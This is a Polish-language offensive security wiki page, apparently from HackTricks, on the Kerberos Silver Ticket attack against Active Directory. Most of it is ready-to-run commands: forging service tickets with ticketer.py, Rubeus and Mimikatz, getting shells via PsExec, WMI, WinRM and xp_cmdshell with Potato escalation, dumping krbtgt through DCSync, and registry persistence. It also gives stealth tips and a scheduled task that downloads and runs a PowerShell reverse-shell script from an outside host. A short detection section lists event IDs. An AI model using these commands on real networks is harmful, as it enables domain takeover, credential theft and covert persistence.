# <span class="translation-source-anchor" id="silver-ticket"></span>Srebrny bilet

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Srebrny bilet

Atak typu **Srebrny bilet** polega na wykorzystaniu biletów usług w środowiskach Active Directory (AD). Metoda ta opiera się na **pozyskaniu skrótu NTLM konta usługi**, na przykład konta komputera, w celu sfałszowania biletu Ticket Granting Service (TGS). Dzięki sfałszowanemu biletowi atakujący może uzyskać dostęp do określonych usług w sieci, **podszywając się pod dowolnego użytkownika**, zwykle w celu uzyskania uprawnień administracyjnych. Podkreśla się, że używanie kluczy AES do fałszowania biletów jest bezpieczniejsze i trudniejsze do wykrycia.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Srebrne bilety są trudniejsze do wykrycia niż złote bilety, ponieważ wymagają jedynie **skrótu konta usługi**, a nie konta krbtgt. Są jednak ograniczone do konkretnej usługi, która jest celem ataku. Co więcej, samo wykradzenie hasła użytkownika.
Ponadto, jeśli przejmiesz **hasło konta z SPN** , możesz użyć go do utworzenia srebrnego biletu i podszywania się pod dowolnego użytkownika wobec tej usługi.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Nowoczesne zmiany w Kerberosie (domeny obsługujące wyłącznie AES)

- Aktualizacje systemu Windows począwszy od **8 listopada 2022 r. (KB5021131)** domyślnie używają w biletach usług **kluczy sesyjnych AES** , jeśli to możliwe, i stopniowo wycofują RC4. Oczekuje się, że do połowy 2026 r. na kontrolerach domeny RC4 będzie **domyślnie wyłączone**, dlatego poleganie na skrótach NTLM/RC4 przy tworzeniu srebrnych biletów coraz częściej kończy się błędem `KRB_AP_ERR_MODIFIED`. Zawsze pozyskuj **klucze AES** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) dla docelowego konta usługi.<sup>[[5]](#references)</sup>
- Jeśli konto usługi ma ograniczenie `msDS-SupportedEncryptionTypes` do AES, musisz sfałszować bilet przy użyciu `/aes256` lub `-aesKey`; RC4 (`/rc4` lub `-nthash`) nie zadziała, nawet jeśli masz skrót NTLM.<sup>[[6]](#references)</sup>
- Klucze kont gMSA/kont komputerów zmieniają się co 30 dni; przed fałszowaniem biletu zrzutuj **bieżący klucz AES** z LSASS, Secretsdump/NTDS lub DCsync.
- OPSEC: domyślny czas ważności biletu w narzędziach wynosi często **10 lat**; ustaw realistyczny czas (np. `-duration 600` minut), aby uniknąć wykrycia z powodu nietypowego czasu ważności.<sup>[[6]](#references)</sup>

Do tworzenia biletów używa się różnych narzędzi w zależności od systemu operacyjnego:

### <span class="translation-source-anchor" id="on-linux"></span>W systemie Linux

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>W systemie Windows

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

Usługa CIFS jest często wskazywana jako cel umożliwiający dostęp do systemu plików ofiary, ale można też wykorzystać inne usługi, takie jak HOST i RPCSS, do wykonywania zadań i zapytań WMI.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Przykład: usługa MSSQL (MSSQLSvc) + Potato — uzyskanie uprawnień SYSTEM

Jeśli masz skrót NTLM (lub klucz AES) konta, do którego należy **zarejestrowany, dokładny SPN usługi SQL**, sfałszowany bilet usługi może zostać zaakceptowany przez tę usługę. Klasa usługi i nazwa hosta w bilecie muszą odpowiadać rzeczywistemu SPN; nie zakładaj, że każda instalacja używa `MSSQLSvc/`. Deklarowana tożsamość musi być również przypisana do loginu SQL z uprawnieniami niezbędnymi do włączenia i uruchomienia `xp_cmdshell`. Pomyślnie wykonane polecenia `xp_cmdshell` działają w kontekście tożsamości procesu usługi SQL (lub skonfigurowanego serwera proxy w przypadku użytkowników niebędących administratorami systemu). Przed rozważeniem osobnej ścieżki Potato sprawdź, czy dla tego **tokena procesu** włączono `SeImpersonatePrivilege`; sama konfiguracja usługi lub SPN tego nie potwierdza.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- Jeśli uzyskany kontekst ma uprawnienie SeImpersonatePrivilege (co często zdarza się w przypadku kont usług), użyj wariantu Potato, aby uzyskać uprawnienia SYSTEM:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Więcej informacji o nadużywaniu MSSQL i włączaniu xp_cmdshell:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Omówienie technik Potato:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Dostępne usługi

| Typ usługi                               | Bilety Silver dla usług                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>HOST</p><p>RPCSS</p>                                                    |
| Zdalne wykonywanie poleceń PowerShell                        | <p>HOST</p><p>HTTP</p><p>W zależności od systemu operacyjnego także:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>Czasami wystarczy poprosić o: WINRM</p> |
| Zaplanowane zadania                            | HOST                                                                       |
| Udział plików systemu Windows, także psexec            | CIFS                                                                       |
| Operacje LDAP, w tym DCSync           | LDAP                                                                       |
| Narzędzia administracji zdalnej serwerami Windows | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Bilety Golden                             | krbtgt                                                                     |

Używając **Rubeus** , możesz **zażądać wszystkich** tych biletów za pomocą parametru:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>Identyfikatory zdarzeń dotyczących biletów Silver

- 4624: Logowanie do konta
- 4634: Wylogowanie z konta
- 4672: Logowanie administratora
- **Brak wcześniejszych zdarzeń 4768/4769 na kontrolerze domeny** dla tego samego klienta/usługi jest częstym wskaźnikiem, że do usługi przedstawiono bezpośrednio sfałszowany bilet TGS.
- Nienaturalnie długi czas ważności biletu lub nieoczekiwany typ szyfrowania (RC4, gdy domena wymusza AES) również rzucają się w oczy w danych 4769/4624.

## <span class="translation-source-anchor" id="persistence"></span>Trwałość

Aby zapobiec zmianie haseł maszyn co 30 dni, ustaw  `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` albo możesz ustawić `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` na wartość większą niż 30 dni, aby określić okres rotacji, po którym hasło maszyny powinno zostać zmienione.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Nadużywanie biletów usługowych

W poniższych przykładach załóżmy, że bilet został uzyskany przez podszycie się pod konto administratora.

### CIFS

Za pomocą tego biletu będziesz mieć dostęp do folderów `C$` i `ADMIN$` przez **SMB** (jeśli są udostępnione) oraz będziesz móc kopiować pliki do części zdalnego systemu plików, wykonując na przykład:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Będziesz również móc uzyskać powłokę na hoście lub wykonywać dowolne polecenia za pomocą **psexec**:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### HOST

Dzięki temu uprawnieniu możesz tworzyć zaplanowane zadania na zdalnych komputerach i wykonywać dowolne polecenia:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### HOST + RPCSS

Za pomocą tych biletów możesz **wykonywać WMI w systemie ofiary**:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

Więcej informacji o **wmiexec** znajdziesz na następującej stronie:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### host + WSMAN (WINRM)

Dzięki dostępowi winrm do komputera możesz **uzyskać do niego dostęp** , a nawet uruchomić PowerShell:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

Na następującej stronie znajdziesz **więcej sposobów łączenia się ze zdalnym hostem za pomocą winrm**:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Pamiętaj, że na zdalnym komputerze musi być **aktywna usługa winrm nasłuchująca połączeń** , aby można było uzyskać do niego dostęp.

### LDAP

Mając to uprawnienie, możesz zrzucić bazę danych kontrolera domeny za pomocą **DCSync**:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**Dowiedz się więcej o DCSync** na stronie:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Bilety Silver w Kerberosie — ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): jak zaatakować Kerberos? — Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Proces obsługi haseł kont komputerów — Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai — 0xdf: bilet Silver + ścieżka Potato](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131: utwardzanie Kerberosa i wycofanie RC4](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Aktualne opcje ticketer.py z Impacket (AES/keytab/czas trwania)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
